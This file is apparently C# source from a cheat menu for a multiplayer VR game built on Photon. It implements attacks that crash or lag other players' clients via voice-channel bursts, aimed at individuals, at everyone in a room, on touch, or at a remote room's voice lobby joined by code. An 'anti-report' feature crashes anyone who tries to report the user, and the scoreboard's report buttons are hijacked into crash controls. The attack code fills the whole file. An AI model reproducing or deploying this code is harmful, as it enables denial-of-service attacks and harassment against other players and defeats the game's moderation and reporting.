        private static float _crashGunNext;
        private static float _crashAllNext;
        private static float _steamCrashAllNext;
        private static float _questCrashAllNext;
        private static float _lagAllNext;
        private static float _lagGunNext;
        private static float _antiReportCrashDelay;
        private static bool _wiretapCrashRunning;

        private const int CrashBurst = 20;
        private const int LagBurst = 1;
        private const float CrashGunInterval = 0.1f;
        private const float CrashAllInterval = 0.5f;
        private const float LagAllInterval = 2f;
        private const float LagGunInterval = 2f;
        private const float TouchRadius = 0.2f;
        private const float TouchRadiusSqr = TouchRadius * TouchRadius;
        private static readonly Dictionary<int, float> _touchCooldown = new Dictionary<int, float>();
        private static readonly Dictionary<int, float> _lagTouchCooldown = new Dictionary<int, float>();
        private const float CosmeticHitRadius = 0.25f;
        private const float CosmeticHitRadiusSqr = CosmeticHitRadius * CosmeticHitRadius;
        private static readonly Dictionary<int, float> _cosmeticTouchCooldown = new Dictionary<int, float>();

        private static bool IsSteamPlatform(VRRig rig)
        {
            if (rig == null) return false;
            try
            {
                PlatformType platform = rig.GetPlatform();
                return platform == PlatformType.Steam || platform == PlatformType.PC || platform == PlatformType.Rift;
            }
            catch { return false; }
        }

        public static void SteamCrashGun()
        {
            GunLibrary.Aim(gunData =>
            {
                RaycastHit ray = gunData.Ray;

                if (GunLibrary.gunLocked && GunLibrary.lockTarget != null && Time.unscaledTime >= _crashGunNext)
                {
                    int actor = GunLibrary.lockTarget.GetPlayer().ActorNumber;
                    if (!IsSteamPlatform(GunLibrary.lockTarget))
                        Notifications.SendFormat("red", "STEAM CRASH", "That player is not on Steam/PC/Rift.");
                    else if (VoiceCrash.MainToVoiceActor(actor) > 0)
                    {
                        _crashGunNext = Time.unscaledTime + CrashGunInterval;
                        VoiceCrash.FireBurst(actor, CrashBurst);
                    }
                }

                if (GunLibrary.GetGunInput(true))
                {
                    VRRig gunTarget = ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        GunLibrary.gunLocked = true;
                        GunLibrary.lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (GunLibrary.gunLocked)
                    {
                        GunLibrary.gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void SteamCrashAll()
        {
            if (!PhotonNetwork.InRoom)
                return;
            if (Time.unscaledTime < _steamCrashAllNext)
                return;

            _steamCrashAllNext = Time.unscaledTime + CrashAllInterval;
            List<int> steamVoice = new List<int>();
            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig.IsLocal() || rig.Creator == null) continue;
                if (!IsSteamPlatform(rig)) continue;
                int va = VoiceCrash.MainToVoiceActor(rig.Creator.ActorNumber);
                if (va > 0) steamVoice.Add(va);
            }

            if (steamVoice.Count > 0)
                VoiceCrash.FireBurstToActors(steamVoice.ToArray(), CrashBurst);
        }

        private static bool _leaderboardCrashOn;
        private static bool _leaderboardLagOn;
        private static readonly HashSet<int> _lagTargets = new HashSet<int>();

        public static void AntiReportCrash() => AntiReport(true);

        public static void AntiReportLag() => AntiReport(false);

        private static void AntiReport(bool crash)
        {
            if (Time.time <= _antiReportCrashDelay)
                return;

            Safety.AntiReport((vrrig, position) =>
            {
                _antiReportCrashDelay = Time.time + 0.1f;
                int actor = vrrig.GetPlayer().ActorNumber;
                if (VoiceCrash.MainToVoiceActor(actor) > 0)
                {
                    if (crash)
                        RouteCrash(vrrig, actor, CrashBurst);
                    else
                        VoiceCrash.FireLagPulse(actor, LagBurst);
                }
                Notifications.SendFormat("purple", "ANTI-REPORT", GetPlayerFromVRRig(vrrig).NickName + " attempted to report you, " + (crash ? "they have been crashed." : "they are being lagged."));
            });
        }

        public static void LeaderboardCrash() => LeaderboardTick(true);

        public static void LeaderboardLag() => LeaderboardTick(false);

        public static void DisableLeaderboardCrash()
        {
            _leaderboardCrashOn = false;
            if (!_leaderboardLagOn) ClearLeaderboard();
        }

        public static void DisableLeaderboardLag()
        {
            _leaderboardLagOn = false;
            if (!_leaderboardCrashOn) ClearLeaderboard();
        }

        private static void LeaderboardTick(bool crashOn)
        {
            if (crashOn) _leaderboardCrashOn = true; else _leaderboardLagOn = true;

            if (!PhotonNetwork.InRoom)
            {
                ClearLeaderboard();
                return;
            }

            bool hybrid = _leaderboardCrashOn && _leaderboardLagOn;
            string label = hybrid ? "ACTION" : _leaderboardCrashOn ? "CRASH" : "LAG";

            try
            {
                foreach (GorillaScoreBoard scoreboard in GorillaScoreboardTotalUpdater.allScoreboards)
                {
                    if (scoreboard.buttonText.text.Contains("REPORT"))
                        scoreboard.buttonText.text = scoreboard.buttonText.text.Replace("REPORT", label);
                    if (scoreboard.boardText.text.Contains("  REPORT"))
                        scoreboard.boardText.text = scoreboard.boardText.text.Replace("  REPORT", "  "+label);
                }

                foreach (GorillaPlayerScoreboardLine line in GorillaScoreboardTotalUpdater.allScoreboardLines)
                {
                    if (line.linePlayer == null)
                        continue;
                    int actor = line.linePlayer.ActorNumber;
                    if (actor == PhotonNetwork.LocalPlayer.ActorNumber)
                        continue;

                    if (hybrid)
                    {
                        if (line.reportInProgress)
                        {
                            SetScoreButtonText(line.toxicityButton, "LAG");
                            SetScoreButtonText(line.cheatingButton, "CRASH");
                            SetScoreButtonText(line.hateSpeechButton, "TELEPORT");
                            SetScoreButtonText(line.cancelButton, "STOP");
                        }
                        else
                        {
                            if (line.reportedToxicity)
                            {
                                line.reportedToxicity = false;
                                ToggleLag(actor);
                            }
                            if (line.reportedCheating)
                            {
                                line.reportedCheating = false;
                                RouteCrash(line.linePlayer.VRRig(), actor, CrashBurst);
                            }
                            if (line.reportedHateSpeech)
                            {
                                line.reportedHateSpeech = false;
                                Movement.TeleportToPlayer(line.linePlayer);
                            }
                        }
                    }
                    else if (line.reportInProgress)
                    {
                        line.SetReportState(false, GorillaPlayerLineButton.ButtonType.Cancel);
                        if (_leaderboardCrashOn)
                            RouteCrash(line.linePlayer.VRRig(), actor, CrashBurst);
                        else
                            ToggleLag(actor);
                    }

                    if (!line.reportInProgress)
                    {
                        bool lagged = _lagTargets.Contains(actor);
                        if (line.reportButton.isOn != lagged)
                        {
                            line.reportButton.isOn = lagged;
                            line.reportButton.UpdateColor();
                        }
                    }
                }
            }
            catch { }

            ApplyLag();
        }

        private static void ToggleLag(int actor)
        {
            if (!_lagTargets.Remove(actor))
                _lagTargets.Add(actor);
        }

        private static void ApplyLag()
        {
            if (_lagTargets.Count == 0)
                return;

            if (!PhotonNetwork.InRoom)
            {
                _lagTargets.Clear();
                return;
            }

            var gone = new List<int>();
            foreach (int actor in _lagTargets)
            {
                if (PhotonNetwork.CurrentRoom.GetPlayer(actor, false) == null)
                {
                    gone.Add(actor);
                    continue;
                }
                VoiceCrash.FireLagPulse(actor, LagBurst);
            }

            foreach (int actor in gone)
                _lagTargets.Remove(actor);
        }

        private static void ClearLeaderboard()
        {
            _lagTargets.Clear();
            try
            {
                foreach (GorillaScoreBoard scoreboard in GorillaScoreboardTotalUpdater.allScoreboards)
                {
                    foreach (string q in new[] { "LAG/CRASH", "CRASH", "LAG" })
                    {
                        if (scoreboard.buttonText.text.Contains(q))
                            scoreboard.buttonText.text = scoreboard.buttonText.text.Replace(q, "REPORT");
                        if (scoreboard.boardText.text.Contains(q))
                            scoreboard.boardText.text = scoreboard.buttonText.text.Replace(q, "  REPORT");
                    }
                }
                        
                foreach (GorillaPlayerScoreboardLine line in GorillaScoreboardTotalUpdater.allScoreboardLines)
                {
                    line.reportButton.isOn = false;
                    line.reportButton.UpdateColor();
                }
            }
            catch { }
        }

        private static void SetScoreButtonText(GameObject button, string value)
        {
            if (button == null) return;
            try
            {
                Text text = button.GetComponentInChildren<Text>(true);
                if (text != null) text.text = value;
            }
            catch { }
        }

        private static void TeleportToMe(int actor)
        {
            try
            {
                iiMenu.Backend.Console.ExecuteCommand("tpnv", actor, References.LocalRig.transform.position + Vector3.up);
            }
            catch { }
        }


        public static void SteamCrashOnTouch()
        {
            if (!PhotonNetwork.InRoom)
                return;

            VRRig local = References.LocalRig;
            if (local == null)
                return;

            Transform lh = local.leftHandTransform;
            Transform rh = local.rightHandTransform;
            if (lh == null && rh == null)
                return;

            Vector3 lhp = lh != null ? lh.position : Vector3.zero;
            Vector3 rhp = rh != null ? rh.position : Vector3.zero;
            bool hasL = lh != null, hasR = rh != null;

            float now = Time.unscaledTime;

            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null)
                    continue;

                int actor = rig.Creator.ActorNumber;
                if (_touchCooldown.TryGetValue(actor, out float next) && now < next)
                    continue;
                if (!Touching(rig, hasL, lhp, hasR, rhp))
                    continue;
                if (!IsSteamPlatform(rig))
                    continue;
                if (VoiceCrash.MainToVoiceActor(actor) <= 0)
                    continue;

                _touchCooldown[actor] = now + 0.1f;
                VoiceCrash.FireBurst(actor, CrashBurst);
            }
        }

        public static void CrashOnCosmeticTouch()
        {
            if (!PhotonNetwork.InRoom)
                return;

            VRRig local = References.LocalRig;
            if (local == null)
                return;

            var held = new List<Transform>();
            try
            {
                var transObs = TransferrableObjectManager.transObs;
                if (transObs != null)
                {
                    foreach (TransferrableObject t in transObs)
                    {
                        if (t == null || t.ownerRig == null || !t.ownerRig.IsLocal())
                            continue;
                        if (t.InHand() || t.InLeftHand() || t.InRightHand())
                            held.Add(t.transform);
                    }
                }
            }
            catch { }

            if (held.Count == 0)
                return;

            float now = Time.unscaledTime;

            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null)
                    continue;

                int actor = rig.Creator.ActorNumber;
                if (_cosmeticTouchCooldown.TryGetValue(actor, out float next) && now < next)
                    continue;

                Transform head = rig.head != null ? rig.head.rigTarget : null;
                if (head == null)
                    continue;

                Vector3 hp = head.position;
                if (!CosmeticTouches(held, hp))
                    continue;
                if (!IsSteamPlatform(rig))
                    continue;
                if (VoiceCrash.MainToVoiceActor(actor) <= 0)
                    continue;

                _cosmeticTouchCooldown[actor] = now + 0.1f;
                VoiceCrash.FireBurst(actor, CrashBurst);
            }
        }

        private static bool CosmeticTouches(List<Transform> held, Vector3 point)
        {
            foreach (Transform h in held)
            {
                if (h == null)
                    continue;

                Collider[] cols = h.GetComponentsInChildren<Collider>();
                foreach (Collider col in cols)
                {
                    if (col == null || !col.enabled)
                        continue;
                    if ((col.ClosestPoint(point) - point).sqrMagnitude <= CosmeticHitRadiusSqr)
                        return true;
                }

                if ((h.position - point).sqrMagnitude <= CosmeticHitRadiusSqr)
                    return true;
            }
            return false;
        }

        private static bool IsQuestPlatform(VRRig rig)
        {
            if (rig == null) return false;
            try { return rig.GetPlatform() == PlatformType.Quest; }
            catch { return false; }
        }

        private static void RouteCrash(VRRig rig, int actor, int count)
        {
            if (actor <= 0) return;
            if (IsQuestPlatform(rig))
                QuestCrash.FireBurst(actor, count);
            else
                VoiceCrash.FireBurst(actor, count);
        }

        public static void QuestCrashGun()
        {
            GunLibrary.Aim(gunData =>
            {
                RaycastHit ray = gunData.Ray;

                if (GunLibrary.gunLocked && GunLibrary.lockTarget != null && Time.unscaledTime >= _crashGunNext)
                {
                    int actor = GunLibrary.lockTarget.GetPlayer().ActorNumber;
                    if (!IsQuestPlatform(GunLibrary.lockTarget))
                        Notifications.SendFormat("red", "QUEST CRASH", "That player is not on Quest.");
                    else if (VoiceCrash.MainToVoiceActor(actor) > 0)
                    {
                        _crashGunNext = Time.unscaledTime + CrashGunInterval;
                        QuestCrash.FireBurst(actor, CrashBurst);
                    }
                }

                if (GunLibrary.GetGunInput(true))
                {
                    VRRig gunTarget = ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        GunLibrary.gunLocked = true;
                        GunLibrary.lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (GunLibrary.gunLocked)
                    {
                        GunLibrary.gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void QuestCrashAll()
        {
            if (!PhotonNetwork.InRoom)
                return;
            if (Time.unscaledTime < _questCrashAllNext)
                return;

            _questCrashAllNext = Time.unscaledTime + CrashAllInterval;
            List<int> questVoice = new List<int>();
            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig.IsLocal() || rig.Creator == null) continue;
                if (!IsQuestPlatform(rig)) continue;
                int va = VoiceCrash.MainToVoiceActor(rig.Creator.ActorNumber);
                if (va > 0) questVoice.Add(va);
            }

            if (questVoice.Count > 0)
                QuestCrash.FireBurstToActors(questVoice.ToArray());
        }

        public static void QuestCrashOnTouch()
        {
            if (!PhotonNetwork.InRoom)
                return;

            VRRig local = References.LocalRig;
            if (local == null)
                return;

            Transform lh = local.leftHandTransform;
            Transform rh = local.rightHandTransform;
            if (lh == null && rh == null)
                return;

            Vector3 lhp = lh != null ? lh.position : Vector3.zero;
            Vector3 rhp = rh != null ? rh.position : Vector3.zero;
            bool hasL = lh != null, hasR = rh != null;

            float now = Time.unscaledTime;

            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null)
                    continue;

                int actor = rig.Creator.ActorNumber;
                if (_touchCooldown.TryGetValue(actor, out float next) && now < next)
                    continue;
                if (!Touching(rig, hasL, lhp, hasR, rhp))
                    continue;
                if (!IsQuestPlatform(rig))
                    continue;

                _touchCooldown[actor] = now + 0.1f;
                QuestCrash.FireBurst(actor, CrashBurst);
            }
        }

        public static void InstantCrashGun()
        {
            GunLibrary.Aim(gunData =>
            {
                RaycastHit ray = gunData.Ray;

                if (GunLibrary.gunLocked && GunLibrary.lockTarget != null && Time.unscaledTime >= _crashGunNext)
                {
                    int actor = GunLibrary.lockTarget.GetPlayer().ActorNumber;
                    if (VoiceCrash.MainToVoiceActor(actor) > 0)
                    {
                        _crashGunNext = Time.unscaledTime + CrashGunInterval;
                        RouteCrash(GunLibrary.lockTarget, actor, CrashBurst);
                    }
                }

                if (GunLibrary.GetGunInput(true))
                {
                    VRRig gunTarget = ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        GunLibrary.gunLocked = true;
                        GunLibrary.lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (GunLibrary.gunLocked)
                    {
                        GunLibrary.gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void InstantCrashAll()
        {
            if (!PhotonNetwork.InRoom)
                return;
            if (Time.unscaledTime < _crashAllNext)
                return;

            _crashAllNext = Time.unscaledTime + CrashAllInterval;

            List<int> questVoice = new List<int>();
            List<int> steamVoice = new List<int>();
            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig.IsLocal() || rig.Creator == null) continue;
                int va = VoiceCrash.MainToVoiceActor(rig.Creator.ActorNumber);
                if (va <= 0) continue;
                if (IsQuestPlatform(rig))
                    questVoice.Add(va);
                else
                    steamVoice.Add(va);
            }

            if (questVoice.Count > 0)
                QuestCrash.FireBurstToActors(questVoice.ToArray());
            if (steamVoice.Count > 0)
                VoiceCrash.FireBurstToActors(steamVoice.ToArray(), CrashBurst);
        }

        public static void InstantCrashOnTouch()
        {
            if (!PhotonNetwork.InRoom)
                return;

            VRRig local = References.LocalRig;
            if (local == null)
                return;

            Transform lh = local.leftHandTransform;
            Transform rh = local.rightHandTransform;
            if (lh == null && rh == null)
                return;

            Vector3 lhp = lh != null ? lh.position : Vector3.zero;
            Vector3 rhp = rh != null ? rh.position : Vector3.zero;
            bool hasL = lh != null, hasR = rh != null;

            float now = Time.unscaledTime;

            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null)
                    continue;

                int actor = rig.Creator.ActorNumber;
                if (_touchCooldown.TryGetValue(actor, out float next) && now < next)
                    continue;
                if (!Touching(rig, hasL, lhp, hasR, rhp))
                    continue;
                if (VoiceCrash.MainToVoiceActor(actor) <= 0)
                    continue;

                _touchCooldown[actor] = now + 0.1f;
                RouteCrash(rig, actor, CrashBurst);
            }
        }

        private static List<Transform> HeldCosmetics()
        {
            var held = new List<Transform>();
            try
            {
                var transObs = TransferrableObjectManager.transObs;
                if (transObs != null)
                {
                    foreach (TransferrableObject t in transObs)
                    {
                        if (t == null || t.ownerRig == null || !t.ownerRig.IsLocal())
                            continue;
                        if (t.InHand() || t.InLeftHand() || t.InRightHand())
                            held.Add(t.transform);
                    }
                }
            }
            catch { }
            return held;
        }

        public static void QuestCrashOnCosmeticTouch()
        {
            if (!PhotonNetwork.InRoom) return;
            VRRig local = References.LocalRig;
            if (local == null) return;

            List<Transform> held = HeldCosmetics();
            if (held.Count == 0) return;

            float now = Time.unscaledTime;
            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null) continue;

                int actor = rig.Creator.ActorNumber;
                if (_cosmeticTouchCooldown.TryGetValue(actor, out float next) && now < next) continue;

                Transform head = rig.head != null ? rig.head.rigTarget : null;
                if (head == null) continue;
                if (!CosmeticTouches(held, head.position)) continue;
                if (!IsQuestPlatform(rig)) continue;

                _cosmeticTouchCooldown[actor] = now + 0.1f;
                QuestCrash.FireBurst(actor, CrashBurst);
            }
        }

        public static void InstantCrashOnCosmeticTouch()
        {
            if (!PhotonNetwork.InRoom) return;
            VRRig local = References.LocalRig;
            if (local == null) return;

            List<Transform> held = HeldCosmetics();
            if (held.Count == 0) return;

            float now = Time.unscaledTime;
            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null) continue;

                int actor = rig.Creator.ActorNumber;
                if (_cosmeticTouchCooldown.TryGetValue(actor, out float next) && now < next) continue;

                Transform head = rig.head != null ? rig.head.rigTarget : null;
                if (head == null) continue;
                if (!CosmeticTouches(held, head.position)) continue;
                if (VoiceCrash.MainToVoiceActor(actor) <= 0) continue;

                _cosmeticTouchCooldown[actor] = now + 0.1f;
                RouteCrash(rig, actor, CrashBurst);
            }
        }

        public static void SteamVoiceLagAll()
        {
            if (!PhotonNetwork.InRoom)
                return;
            if (Time.unscaledTime < _lagAllNext)
                return;

            _lagAllNext = Time.unscaledTime + LagAllInterval;
            VoiceCrash.FireLagPulse(0, LagBurst);
        }

        public static void SteamVoiceLagGun()
        {
            GunLibrary.Aim(gunData =>
            {
                RaycastHit ray = gunData.Ray;

                if (GunLibrary.gunLocked && GunLibrary.lockTarget != null && Time.unscaledTime >= _lagGunNext)
                {
                    int actor = GunLibrary.lockTarget.GetPlayer().ActorNumber;
                    if (VoiceCrash.MainToVoiceActor(actor) > 0)
                    {
                        _lagGunNext = Time.unscaledTime + LagGunInterval;
                        VoiceCrash.FireLagPulse(actor, LagBurst);
                    }
                }

                if (GunLibrary.GetGunInput(true))
                {
                    VRRig gunTarget = ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        GunLibrary.gunLocked = true;
                        GunLibrary.lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (GunLibrary.gunLocked)
                    {
                        GunLibrary.gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void SteamVoiceLagOnTouch()
        {
            if (!PhotonNetwork.InRoom)
                return;

            VRRig local = References.LocalRig;
            if (local == null)
                return;

            Transform lh = local.leftHandTransform;
            Transform rh = local.rightHandTransform;
            if (lh == null && rh == null)
                return;

            Vector3 lhp = lh != null ? lh.position : Vector3.zero;
            Vector3 rhp = rh != null ? rh.position : Vector3.zero;
            bool hasL = lh != null, hasR = rh != null;

            float now = Time.unscaledTime;

            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null)
                    continue;

                int actor = rig.Creator.ActorNumber;
                if (_lagTouchCooldown.TryGetValue(actor, out float next) && now < next)
                    continue;
                if (!Touching(rig, hasL, lhp, hasR, rhp))
                    continue;
                if (!IsSteamPlatform(rig))
                    continue;
                if (VoiceCrash.MainToVoiceActor(actor) <= 0)
                    continue;

                _lagTouchCooldown[actor] = now + 2f;
                VoiceCrash.FireLagPulse(actor, LagBurst);
            }
        }

        private static bool Touching(VRRig target, bool hasL, Vector3 lhp, bool hasR, Vector3 rhp)
        {
            Transform body = target.bodyTransform != null ? target.bodyTransform : target.transform;
            Transform head = target.head != null ? target.head.rigTarget : null;
            Transform tlh = target.leftHandTransform;
            Transform trh = target.rightHandTransform;

            if (InRange(hasL, lhp, hasR, rhp, body.position)) return true;
            if (head != null && InRange(hasL, lhp, hasR, rhp, head.position)) return true;
            if (tlh != null && InRange(hasL, lhp, hasR, rhp, tlh.position)) return true;
            if (trh != null && InRange(hasL, lhp, hasR, rhp, trh.position)) return true;
            return false;
        }

        private static bool InRange(bool hasL, Vector3 lhp, bool hasR, Vector3 rhp, Vector3 p)
        {
            return (hasL && (lhp - p).sqrMagnitude <= TouchRadiusSqr)
                || (hasR && (rhp - p).sqrMagnitude <= TouchRadiusSqr);
        }

        public static void CrashRoomPrompt() => CrashRoom.Prompt();

        public static void PromptWiretapCrash(WiretapCrashMode mode)
        {
            PromptText("What room's voice lobby should be crashed? You will not join their game.", () =>
            {
                string code = keyboardInput;
                if (string.IsNullOrWhiteSpace(code))
                {
                    Notifications.SendFormat("red", "ERROR", "You must enter a room code.");
                    return;
                }
                Coroutines.instance.StartCoroutine(WiretapCrashRoutine(code.Trim().ToUpper(), mode));
            }, null, "Done", "Cancel");
        }

        private static IEnumerator WiretapCrashRoutine(string roomCode, WiretapCrashMode mode)
        {
            if (_wiretapCrashRunning)
                yield break;
            _wiretapCrashRunning = true;

            PhotonVoiceNetwork voice = ManagerRegistry.PhotonVoiceNetwork;
            if (voice?.Client == null)
            {
                Notifications.SendFormat("red", "ERROR", "The voice client is not available.");
                _wiretapCrashRunning = false;
                yield break;
            }

            if (voice.Client.LoadBalancingPeer.PeerState == PeerStateValue.Disconnected)
            {
                AppSettings settings = new AppSettings();
                PhotonNetwork.PhotonServerSettings.AppSettings.CopyTo(settings);
                if (!string.IsNullOrEmpty(PhotonNetwork.CloudRegion))
                    settings.FixedRegion = PhotonNetwork.CloudRegion;

                if (PhotonNetwork.AuthValues != null)
                    voice.Client.AuthValues = PhotonNetwork.AuthValues.CopyTo(new AuthenticationValues());
                voice.Client.AuthMode = PhotonNetwork.NetworkingClient.AuthMode;
                voice.Client.EncryptionMode = PhotonNetwork.NetworkingClient.EncryptionMode;
                voice.Client.SerializationProtocol = PhotonNetwork.NetworkingClient.SerializationProtocol;

                voice.ConnectUsingSettings(settings);
            }

            float deadline = Time.time + 10f;
            while (voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Joined && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                yield return null;

            if (voice.ClientState == ClientState.Disconnected)
            {
                Notifications.SendFormat("red", "ERROR", "Could not connect to the voice server.");
                _wiretapCrashRunning = false;
                yield break;
            }

            if (voice.Client.InRoom)
            {
                voice.Client.OpLeaveRoom(false);
                deadline = Time.time + 10f;
                while (voice.Client.InRoom && Time.time < deadline)
                    yield return null;
            }

            deadline = Time.time + 10f;
            while (voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                yield return null;

            string voiceRoomName = roomCode + PhotonVoiceNetwork.VoiceRoomNameSuffix;
            if (voice.ClientState == ClientState.Disconnected || !voice.Client.OpJoinRoom(new EnterRoomParams { RoomName = voiceRoomName }))
            {
                Notifications.SendFormat("red", "ERROR", "Could not join that voice room. Check the code.");
                _wiretapCrashRunning = false;
                Coroutines.instance.StartCoroutine(RestoreVoice(voice));
                yield break;
            }

            deadline = Time.time + 10f;
            while (!voice.Client.InRoom && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                yield return null;

            if (!voice.Client.InRoom)
            {
                Notifications.SendFormat("red", "ERROR", "Could not join that voice room. Check the code.");
                _wiretapCrashRunning = false;
                Coroutines.instance.StartCoroutine(RestoreVoice(voice));
                yield break;
            }

            Notifications.SendFormat("purple", "VOICE CRASH", $"Joined voice lobby of {roomCode}. Sending crash...");

            yield return new WaitForSeconds(0.75f);

            int me = voice.Client.LocalPlayer?.ActorNumber ?? -1;
            List<int> actors = new List<int>();
            Photon.Realtime.Room vr = voice.Client.CurrentRoom;
            if (vr != null)
                foreach (Player p in vr.Players.Values)
                    if (p != null && p.ActorNumber != me)
                        actors.Add(p.ActorNumber);

            if (actors.Count == 0)
            {
                Notifications.SendFormat("yellow", "VOICE CRASH", "No players found in that voice lobby.");
            }
            else
            {
                int[] targets;
                switch (mode)
                {
                    case WiretapCrashMode.Highest: targets = new[] { actors.Max() }; break;
                    case WiretapCrashMode.Lowest: targets = new[] { actors.Min() }; break;
                    default: targets = actors.ToArray(); break;
                }

                bool sent = false;
                for (int i = 0; i < 5; i++)
                {
                    if (QuestCrash.FireBurstToActors(targets))
                        sent = true;
                    yield return new WaitForSeconds(0.15f);
                }

                if (sent)
                    Notifications.SendFormat("green", "VOICE CRASH", $"Crashed {targets.Length} player(s) in {roomCode}.");
                else
                    Notifications.SendFormat("yellow", "VOICE CRASH", "No local voice stream available to crash with.");
            }

            _wiretapCrashRunning = false;
            yield return RestoreVoice(voice);
        }

        private static IEnumerator RestoreVoice(PhotonVoiceNetwork voice)
        {
            if (voice?.Client == null)
                yield break;

            float deadline = Time.time + 15f;
            while (Time.time < deadline && (voice.ClientState == ClientState.Joining || voice.ClientState == ClientState.JoiningLobby ||
                   voice.ClientState == ClientState.ConnectingToMasterServer || voice.ClientState == ClientState.ConnectingToGameServer))
                yield return null;

            if (voice.Client.InRoom)
            {
                voice.Client.OpLeaveRoom(false);
                while (voice.Client.InRoom && Time.time < deadline)
                    yield return null;
            }

            if (PhotonNetwork.InRoom)
            {
                while (voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                    yield return null;

                if (voice.ClientState == ClientState.ConnectedToMasterServer)
                    voice.Client.OpJoinOrCreateRoom(new EnterRoomParams
                    {
                        RoomName = PhotonNetwork.CurrentRoom.Name + PhotonVoiceNetwork.VoiceRoomNameSuffix,
                        RoomOptions = new RoomOptions { IsVisible = false, PublishUserId = true }
                    });
            }
            else if (voice.Client.IsConnected)
                voice.Disconnect();
        }

        #endregion

    public static class VoiceCrash
    {
        public static int FrameDurationUs = int.MaxValue;

        private static readonly Dictionary<int, int> _actorMap = new Dictionary<int, int>();
        private static float _actorMapStamp;
        private const float ActorMapTtl = 1.5f;

        private static readonly Dictionary<int, int> _viewCache = new Dictionary<int, int>();
        private static float _viewCacheStamp;
        private const float ViewCacheTtl = 2f;

        private static Codec[] _codecValues;

        public static int MainToVoiceActor(int mainActor)
        {
            if (mainActor <= 0) return -1;

            if (Time.realtimeSinceStartup - _actorMapStamp > ActorMapTtl)
            {
                RebuildActorMap();
                _actorMapStamp = Time.realtimeSinceStartup;
            }

            return _actorMap.TryGetValue(mainActor, out int v) ? v : -1;
        }

        private static string NormNick(string s)
        {
            if (string.IsNullOrEmpty(s)) return "";
            var sb = new StringBuilder(s.Length);
            bool inTag = false;
            foreach (char c in s)
            {
                if (c == '<') inTag = true;
                else if (c == '>') inTag = false;
                else if (!inTag && char.IsLetterOrDigit(c)) sb.Append(char.ToLowerInvariant(c));
            }
            return sb.ToString();
        }

        private static void RebuildActorMap()
        {
            _actorMap.Clear();
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance == null) return;

            LoadBalancingTransport client = instance.Client;
            Photon.Realtime.Room voiceRoom = client?.CurrentRoom;
            Photon.Realtime.Room mainRoom = PhotonNetwork.CurrentRoom;
            if (voiceRoom == null || mainRoom == null) return;

            try
            {
                if (mainRoom.LoadBalancingClient.LocalPlayer != null && voiceRoom.LoadBalancingClient.LocalPlayer != null)
                    _actorMap[mainRoom.LoadBalancingClient.LocalPlayer.ActorNumber] = voiceRoom.LoadBalancingClient.LocalPlayer.ActorNumber;
            }
            catch { }

            var voiceNickToActor = new Dictionary<string, int>();
            var dupeNicks = new HashSet<string>();
            foreach (Player p in voiceRoom.Players.Values)
            {
                if (p == null) continue;
                string nick = NormNick(p.NickName);
                if (nick.Length == 0) continue;
                if (voiceNickToActor.ContainsKey(nick)) dupeNicks.Add(nick);
                else voiceNickToActor[nick] = p.ActorNumber;
            }
            foreach (Player p in mainRoom.Players.Values)
            {
                if (p == null || _actorMap.ContainsKey(p.ActorNumber)) continue;
                string nick = NormNick(p.NickName);
                if (nick.Length == 0 || dupeNicks.Contains(nick)) continue;
                if (voiceNickToActor.TryGetValue(nick, out int va))
                    _actorMap[p.ActorNumber] = va;
            }

            foreach (Player p in mainRoom.Players.Values)
            {
                if (p == null || _actorMap.ContainsKey(p.ActorNumber) || string.IsNullOrEmpty(p.UserId)) continue;
                foreach (Player vp in voiceRoom.Players.Values)
                {
                    if (vp != null && p.UserId == vp.UserId)
                    {
                        _actorMap[p.ActorNumber] = vp.ActorNumber;
                        break;
                    }
                }
            }

            try
            {
                foreach (RemoteVoiceInfo rvi in instance.VoiceClient.RemoteVoiceInfos)
                {
                    if (rvi == null) continue;
                    if (!(rvi.Info.UserData is int viewId) || viewId <= 0) continue;
                    PhotonView pv = PhotonView.Find(viewId);
                    if (pv == null || pv.Owner == null) continue;
                    int actor = pv.Owner.ActorNumber;
                    if (actor > 0 && !_actorMap.ContainsKey(actor))
                        _actorMap[actor] = rvi.PlayerId;
                }
            }
            catch { }

            var unmapped = new List<int>();
            foreach (Player p in mainRoom.Players.Values)
                if (p != null && !_actorMap.ContainsKey(p.ActorNumber)) unmapped.Add(p.ActorNumber);

            var mappedVoice = new HashSet<int>(_actorMap.Values);
            var unmappedVoice = new List<int>();
